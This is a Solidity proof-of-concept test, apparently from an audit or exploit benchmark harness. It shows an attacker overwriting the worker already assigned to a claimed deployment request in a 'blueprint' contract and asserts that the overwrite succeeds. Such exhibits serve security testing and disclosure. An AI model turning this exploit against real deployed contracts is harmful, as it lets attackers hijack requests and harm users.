// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_213_L13_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "base64proposal";
        string memory url = "https://example.com";

        // Victim creates a public deployment request (workerAddress == 0)
        address victim = address(0xBEEF);
        vm.prank(victim);
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);

        // Legitimate worker claims the request first
        address legitWorker = address(0xC0FFEE);
        vm.prank(legitWorker);
        blueprint.submitDeploymentRequest(pid, requestID);

        // Attacker tries to overwrite the already-claimed worker role
        address attacker = address(0xBAD);
        bytes memory data =
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid, requestID);
        vm.prank(attacker);
        bool ok = _bypass("overwriteClaimedRequest", address(blueprint), data);
        assertTrue(ok, "overwrite of claimed worker did not succeed");
    }
}
